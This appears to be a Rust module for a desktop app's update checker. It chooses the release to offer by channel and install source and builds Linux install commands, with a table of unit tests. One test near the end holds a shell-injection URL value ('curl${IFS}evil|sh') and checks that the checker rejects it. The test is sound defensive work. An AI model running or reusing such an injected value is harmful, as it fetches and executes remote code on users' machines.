//! What a check offers: the newest release the channel allows, only when it is newer than this
//! build, so leaving rc never downgrades.

use std::cmp::Ordering;

use semver::Version;

use super::manifest::{Asset, Manifest};
use super::{InstallSource, ReleaseChannel};

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Offer {
    pub version: Version,
    pub notes: String,
    pub action: Action,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Action {
    /// macOS and the Windows installer: download, verify, install, relaunch.
    SelfUpdate(Asset),
    /// A Linux package: the line the user runs, and the package it fetches.
    Command { line: String, url: String },
}

/// `stable` carrying a prerelease is a publishing bug and counts as no stable release. Build
/// metadata never orders releases.
pub fn offer(
    channel: ReleaseChannel,
    current: &Version,
    stable: Option<&Manifest>,
    rc: Option<&Manifest>,
    source: InstallSource,
) -> Option<Offer> {
    let stable = stable.filter(|m| m.version.pre.is_empty());
    let candidate = match source.package_channel().unwrap_or(channel) {
        ReleaseChannel::Stable => stable,
        ReleaseChannel::Rc => [stable, rc]
            .into_iter()
            .flatten()
            .max_by(|a, b| a.version.cmp_precedence(&b.version)),
    }?;
    if candidate.version.cmp_precedence(current) != Ordering::Greater {
        return None;
    }
    let asset = candidate.platforms.get(source.platform_key())?;
    Some(Offer {
        version: candidate.version.clone(),
        notes: candidate.notes.clone(),
        action: action(source, asset)?,
    })
}

fn action(source: InstallSource, asset: &Asset) -> Option<Action> {
    let url = asset.shell_url();
    let line = match source {
        InstallSource::MacApp | InstallSource::Nsis => {
            return Some(Action::SelfUpdate(asset.clone()))
        }
        InstallSource::Deb => format!(
            "curl -fLO {} && sudo apt install ./{}",
            url.as_deref()?,
            asset.file_name()?
        ),
        InstallSource::Rpm => format!("sudo dnf upgrade {}", url.as_deref()?),
        InstallSource::Aur | InstallSource::AurRc => "paru -Syu".to_string(),
    };
    Some(Action::Command { line, url: url? })
}

#[cfg(test)]
mod tests {
    use std::collections::BTreeMap;

    use super::*;
    use crate::update::manifest::{DARWIN_AARCH64, LINUX_DEB, LINUX_RPM, WINDOWS_X86_64};

    const BASE: &str = "https://github.com/o/r/releases/download";

    fn v(text: &str) -> Version {
        Version::parse(text).unwrap()
    }

    /// Every platform key, each named the way the publish names its asset.
    fn manifest(version: &str) -> Manifest {
        let asset = |name: String| Asset {
            url: format!("{BASE}/v{version}/{name}"),
            signature: Some("c2ln".into()),
        };
        let platforms = BTreeMap::from([
            (
                DARWIN_AARCH64.to_string(),
                asset(format!("hyprlayer-desktop_{version}_aarch64.app.tar.gz")),
            ),
            (
                WINDOWS_X86_64.to_string(),
                asset(format!("hyprlayer-desktop_{version}_x64-setup.exe")),
            ),
            (
                LINUX_DEB.to_string(),
                asset(format!("hyprlayer-desktop_{version}_amd64.deb")),
            ),
            (
                LINUX_RPM.to_string(),
                asset(format!("hyprlayer-desktop-{version}.x86_64.rpm")),
            ),
        ]);
        Manifest {
            version: v(version),
            notes: format!("notes for {version}"),
            pub_date: None,
            platforms,
        }
    }

    fn offered(
        channel: ReleaseChannel,
        current: &str,
        stable: Option<&str>,
        rc: Option<&str>,
        source: InstallSource,
    ) -> Option<String> {
        let (stable, rc) = (stable.map(manifest), rc.map(manifest));
        offer(channel, &v(current), stable.as_ref(), rc.as_ref(), source)
            .map(|o| o.version.to_string())
    }

    /// (case, channel, current, latest.json, rc.json, source, offered version)
    type Row = (
        &'static str,
        ReleaseChannel,
        &'static str,
        Option<&'static str>,
        Option<&'static str>,
        InstallSource,
        Option<&'static str>,
    );

    #[test]
    fn the_offer_table() {
        use InstallSource::*;
        use ReleaseChannel::*;
        let cases: &[Row] = &[
            (
                "a newer stable is offered",
                Stable,
                "0.9.3",
                Some("0.9.4"),
                None,
                Nsis,
                Some("0.9.4"),
            ),
            (
                "leaving rc never downgrades",
                Stable,
                "0.10.0-rc.1",
                Some("0.9.4"),
                Some("0.10.0-rc.2"),
                MacApp,
                None,
            ),
            (
                "stable moves on at the first stable above the rc",
                Stable,
                "0.10.0-rc.2",
                Some("0.10.0"),
                Some("0.10.0-rc.2"),
                MacApp,
                Some("0.10.0"),
            ),
            (
                "stable ignores rc.json",
                Stable,
                "0.9.3",
                Some("0.9.3"),
                Some("0.10.0-rc.1"),
                Nsis,
                None,
            ),
            (
                "rc takes rc.json when it is greater",
                Rc,
                "0.10.0-rc.1",
                Some("0.9.4"),
                Some("0.10.0-rc.2"),
                Nsis,
                Some("0.10.0-rc.2"),
            ),
            (
                "rc takes stable when it is greater",
                Rc,
                "0.10.0-rc.2",
                Some("0.10.0"),
                Some("0.10.0-rc.2"),
                Nsis,
                Some("0.10.0"),
            ),
            (
                "rc with no rc.json yet still sees stable",
                Rc,
                "0.9.3",
                Some("0.9.4"),
                None,
                Nsis,
                Some("0.9.4"),
            ),
            (
                "rc.10 is above rc.2",
                Rc,
                "0.10.0-rc.2",
                None,
                Some("0.10.0-rc.10"),
                Nsis,
                Some("0.10.0-rc.10"),
            ),
            (
                "a point release rc.3.1 is above rc.3",
                Rc,
                "0.10.0-rc.3",
                Some("0.9.4"),
                Some("0.10.0-rc.3.1"),
                Nsis,
                Some("0.10.0-rc.3.1"),
            ),
            (
                "an equal version is no offer",
                Rc,
                "0.10.0-rc.2",
                Some("0.9.4"),
                Some("0.10.0-rc.2"),
                Nsis,
                None,
            ),
            (
                "stable refuses a prerelease in latest.json",
                Stable,
                "0.9.3",
                Some("0.10.0-rc.1"),
                None,
                Nsis,
                None,
            ),
            (
                "rc skips a prerelease in latest.json",
                Rc,
                "0.9.3",
                Some("0.11.0-rc.1"),
                Some("0.10.0-rc.1"),
                Nsis,
                Some("0.10.0-rc.1"),
            ),
            (
                "build metadata is ignored",
                Stable,
                "0.9.4+abc",
                Some("0.9.4+def"),
                None,
                Nsis,
                None,
            ),
            (
                "build metadata is ignored when newer",
                Stable,
                "0.9.4+abc",
                Some("0.9.5+def"),
                None,
                Nsis,
                Some("0.9.5+def"),
            ),
            (
                "the aur package is stable whatever the file says",
                Rc,
                "0.9.3",
                Some("0.9.3"),
                Some("0.10.0-rc.1"),
                Aur,
                None,
            ),
            (
                "the aur-rc package is rc whatever the file says",
                Stable,
                "0.9.3",
                Some("0.9.3"),
                Some("0.10.0-rc.1"),
                AurRc,
                Some("0.10.0-rc.1"),
            ),
            (
                "aur-rc carries stable once it is greater",
                Stable,
                "0.10.0-rc.1",
                Some("0.10.0"),
                Some("0.10.0-rc.1"),
                AurRc,
                Some("0.10.0"),
            ),
            (
                "no manifest is no offer",
                Rc,
                "0.9.3",
                None,
                None,
                Deb,
                None,
            ),
        ];
        for (name, channel, current, stable, rc, source, expected) in cases {
            assert_eq!(
                offered(*channel, current, *stable, *rc, *source).as_deref(),
                *expected,
                "{name}"
            );
        }
    }

    #[test]
    fn a_missing_platform_key_is_no_offer() {
        let mut stable = manifest("0.9.4");
        stable.platforms.remove(DARWIN_AARCH64);
        stable.platforms.remove(LINUX_RPM);
        let current = v("0.9.3");
        let go = |source| {
            offer(
                ReleaseChannel::Stable,
                &current,
                Some(&stable),
                None,
                source,
            )
        };
        assert_eq!(go(InstallSource::MacApp), None);
        assert_eq!(go(InstallSource::Rpm), None);
        assert!(go(InstallSource::Nsis).is_some());
        assert!(go(InstallSource::Deb).is_some());
    }

    #[test]
    fn each_source_gets_its_action() {
        let stable = manifest("0.9.4");
        let current = v("0.9.3");
        let action = |source| {
            offer(
                ReleaseChannel::Stable,
                &current,
                Some(&stable),
                None,
                source,
            )
            .unwrap()
            .action
        };
        let deb_url = format!("{BASE}/v0.9.4/hyprlayer-desktop_0.9.4_amd64.deb");
        let rpm_url = format!("{BASE}/v0.9.4/hyprlayer-desktop-0.9.4.x86_64.rpm");
        assert_eq!(
            action(InstallSource::Deb),
            Action::Command {
                line: format!(
                    "curl -fLO {deb_url} && sudo apt install ./hyprlayer-desktop_0.9.4_amd64.deb"
                ),
                url: deb_url.clone(),
            }
        );
        assert_eq!(
            action(InstallSource::Rpm),
            Action::Command {
                line: format!("sudo dnf upgrade {rpm_url}"),
                url: rpm_url,
            }
        );
        assert_eq!(
            action(InstallSource::Aur),
            Action::Command {
                line: "paru -Syu".into(),
                url: deb_url,
            }
        );
        assert_eq!(
            action(InstallSource::MacApp),
            Action::SelfUpdate(stable.platforms[DARWIN_AARCH64].clone())
        );
        assert_eq!(
            action(InstallSource::Nsis),
            Action::SelfUpdate(stable.platforms[WINDOWS_X86_64].clone())
        );
    }

    #[test]
    fn a_package_url_a_shell_would_read_twice_is_no_offer() {
        let mut stable = manifest("0.9.4");
        stable.platforms.get_mut(LINUX_DEB).unwrap().url =
            "https://example.com/x.deb;curl${IFS}evil|sh".into();
        let offer = offer(
            ReleaseChannel::Stable,
            &v("0.9.3"),
            Some(&stable),
            None,
            InstallSource::Deb,
        );
        assert_eq!(offer, None);
    }

    #[test]
    fn the_offer_carries_its_notes() {
        let rc = manifest("0.10.0-rc.2");
        let offer = offer(
            ReleaseChannel::Rc,
            &v("0.10.0-rc.1"),
            None,
            Some(&rc),
            InstallSource::Nsis,
        )
        .unwrap();
        assert_eq!(offer.notes, "notes for 0.10.0-rc.2");
    }
}
